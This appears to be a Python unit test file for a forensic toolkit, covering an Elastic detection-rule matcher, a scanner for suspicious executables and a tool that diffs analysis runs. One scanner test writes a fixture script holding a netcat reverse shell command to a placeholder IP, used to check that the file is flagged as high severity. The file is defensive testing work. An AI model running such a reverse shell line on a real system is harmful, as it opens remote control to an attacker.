#!/usr/bin/env python3
# ==============================================================================
# tests/unit/test_coverage_boost.py — targeted tests for under-covered modules
# (elastic_behavior_matcher, analyze_suspicious_files, diff_runs).
# ==============================================================================

from __future__ import annotations

import hashlib
import json
import os
import stat
import sys
import tempfile
import unittest
from pathlib import Path

_HERE = Path(__file__).resolve().parent
_MODULES = _HERE.parent.parent / "modules"
for _d in (_MODULES,
           _MODULES / "core", _MODULES / "analyzers",
           _MODULES / "intel", _MODULES / "reporting"):
    if str(_d) not in sys.path:
        sys.path.insert(0, str(_d))

from elastic_behavior_matcher import (  # noqa: E402
    _signal_matches,
    evaluate,
    extract_signals,
    parse_toml,
)
from analyze_suspicious_files import (  # noqa: E402
    _has_shebang,
    _is_elf,
    _is_etc_exec_ok,
    _is_executable,
    _is_skipped,
    _scan,
    _sha256,
)
from diff_runs import (  # noqa: E402
    _hash_file,
    _inventory,
    _triage_metrics,
    diff,
)

try:
    import tomllib  # type: ignore  # Python 3.11+
except ImportError:  # pragma: no cover
    tomllib = None


class TestElasticBehaviorMatcher(unittest.TestCase):
    def test_extract_signals_keeps_path_literals(self):
        q = 'process.executable like "/tmp/evil" and process.args in ("/bin/sh", "-c")'
        sigs = extract_signals(q)
        self.assertIn("/tmp/evil", sigs)
        self.assertIn("/bin/sh", sigs)

    def test_extract_signals_ignores_generic_tokens(self):
        sigs = extract_signals('process.name == "bash" and process == "linux"')
        self.assertEqual(sigs, [])

    def test_extract_signals_caps_at_80(self):
        q = " and ".join(f'process.path == "/x{i}"' for i in range(200))
        self.assertLessEqual(len(extract_signals(q)), 80)

    def test_signal_matches_exact_and_glob(self):
        self.assertTrue(_signal_matches("/bin/sh", "ran /bin/sh -c x"))
        self.assertTrue(_signal_matches("/tmp/*", "file written under /tmp/abc"))
        self.assertFalse(_signal_matches("/nonexistent", "no match here"))

    def test_signal_matches_generic_never_scores(self):
        for g in ("/*", "/bin/*", "/usr/*", "/etc/*", "/home/*"):
            self.assertFalse(_signal_matches(g, "anything"))

    def test_evaluate_scores_matches(self):
        rule = {
            "id": "T1", "name": "Test rule",
            "mitre_techniques": ["T1059"], "mitre_tactics": ["execution"],
            "query": 'process.executable like "/tmp/*" and process.args in ("/bin/sh",)',
        }
        r = evaluate(rule, "attack: executed /tmp/evil via /bin/sh")
        self.assertEqual(r["id"], "T1")
        self.assertEqual(r["signals_total"], 2)
        self.assertEqual(r["signals_matched"], 2)
        self.assertEqual(r["score"], 100.0)

    @unittest.skipIf(tomllib is None, "tomllib not available")
    def test_parse_toml(self):
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "rule.toml"
            p.write_text(
                '[rule]\nid = "abc"\nname = "Test"\ndescription = "d"\n'
                'os_list = ["linux"]\nquery = \'process.name == "x"\'\n\n'
                '[[threat]]\n'
                '[[threat.technique]]\nid = "T1059"\nname = "X"\n'
                '[threat.tactic]\nid = "TA0002"\nname = "Y"\n',
                encoding="utf-8",
            )
            r = parse_toml(p)
            self.assertIsNotNone(r)
            self.assertEqual(r["id"], "abc")
            self.assertEqual(r["mitre_techniques"], ["T1059"])
            self.assertEqual(r["mitre_tactics"], ["TA0002"])

    def test_parse_toml_missing_file(self):
        self.assertIsNone(parse_toml(Path("/nonexistent/x.toml")))


class TestAnalyzeSuspiciousFiles(unittest.TestCase):
    def test_is_executable(self):
        self.assertTrue(_is_executable(0o755))
        self.assertTrue(_is_executable(0o111))
        self.assertFalse(_is_executable(0o644))

    def test_is_skipped_and_etc_exec_ok(self):
        self.assertTrue(_is_skipped("/var/lib/dpkg/info/x.list"))
        self.assertTrue(_is_skipped("/usr/share/doc/x/README"))
        self.assertFalse(_is_skipped("/tmp/x"))
        self.assertTrue(_is_etc_exec_ok("/etc/init.d/ssh"))
        self.assertFalse(_is_etc_exec_ok("/etc/passwd"))

    def test_elf_shebang_sha256(self):
        with tempfile.TemporaryDirectory() as td:
            d = Path(td)
            elf = d / "a.elf"
            elf.write_bytes(b"\x7fELF" + b"\x00" * 16)
            self.assertTrue(_is_elf(elf))

            sh = d / "s.sh"
            sh.write_bytes(b"#!/bin/bash\necho hi\n")
            self.assertTrue(_has_shebang(sh))

            plain = d / "p.txt"
            plain.write_bytes(b"hello")
            self.assertFalse(_is_elf(plain))
            self.assertFalse(_has_shebang(plain))
            self.assertEqual(_sha256(plain), hashlib.sha256(b"hello").hexdigest())
            self.assertEqual(_sha256(d / "missing"), "")

    def test_scan_detects_executable_in_tmp(self):
        with tempfile.TemporaryDirectory() as td:
            root = Path(td) / "root"
            out = Path(td) / "out"
            root.mkdir(); out.mkdir()
            (root / "tmp").mkdir(parents=True)
            (root / "etc").mkdir(parents=True)
            evil = root / "tmp" / "evil.sh"
            evil.write_text("#!/bin/bash\nnc -e /bin/sh 1.2.3.4 4444\n", encoding="utf-8")
            os.chmod(evil, 0o755)
            (root / "etc" / "hostname").write_text("demo", encoding="utf-8")  # not exec
            _scan(root, out)
            data = json.loads((out / "suspicious_files.json").read_text(encoding="utf-8"))
            self.assertEqual(len(data["findings"]), 1)
            self.assertEqual(data["findings"][0]["severity"], "HIGH")
            self.assertEqual(data["findings"][0]["path"], "/tmp/evil.sh")
            self.assertTrue(data["findings"][0]["executable"])
            self.assertTrue((out / "suspicious_files.txt").is_file())


class TestDiffRuns(unittest.TestCase):
    def test_hash_file(self):
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "f"
            p.write_bytes(b"abc")
            self.assertEqual(_hash_file(p), hashlib.sha256(b"abc").hexdigest())
            self.assertEqual(_hash_file(Path(td) / "missing"), "")

    def test_inventory_and_diff(self):
        with tempfile.TemporaryDirectory() as td:
            a = Path(td) / "a"
            b = Path(td) / "b"
            a.mkdir(); b.mkdir()
            (a / "x.txt").write_text("same", encoding="utf-8")
            (b / "x.txt").write_text("same", encoding="utf-8")
            (b / "new.txt").write_text("new", encoding="utf-8")
            (a / "old.txt").write_text("old", encoding="utf-8")

            ia = _inventory(a)
            self.assertIn("x.txt", ia)
            self.assertIn("old.txt", ia)

            lines = "\n".join(diff(a, b))
            self.assertIn("[NEW]  new.txt", lines)
            self.assertIn("[REMOVED] old.txt", lines)

    def test_triage_metrics(self):
        with tempfile.TemporaryDirectory() as td:
            d = Path(td)
            triage = d / "reports" / "TRIAGE_SUMMARY.txt"
            triage.parent.mkdir(parents=True, exist_ok=True)
            triage.write_text("Metric A: 5\nMetric B: 7\n", encoding="utf-8")
            m = _triage_metrics(d)
            self.assertEqual(m.get("Metric A"), "5")
            self.assertEqual(m.get("Metric B"), "7")
            self.assertEqual(_triage_metrics(d / "nope"), {})


if __name__ == "__main__":
    unittest.main()
